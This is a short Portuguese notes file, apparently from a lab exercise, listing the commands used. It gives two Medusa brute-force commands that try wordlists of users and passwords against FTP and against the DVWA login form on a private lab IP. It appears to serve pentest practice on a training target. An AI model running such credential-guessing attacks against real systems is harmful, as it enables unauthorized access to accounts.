# Comandos usados
Ataque a um ftp usando wordlist para usuarios e senhas

`**medusa** -h 192.168.0.206 -U users.txt -P pass.txt -M ftp -t 6`

Ataque a uma pagina web

    **medusa** -h 192.168.0.206 -U users.txt -P pass.txt -M http  
    -m PAGE:'/dvwa/login.php'  
    -m FORM:'username=^USER^&password=^PASS^&Login=Login'  
    -m 'FAIL=Login failed' -t 6



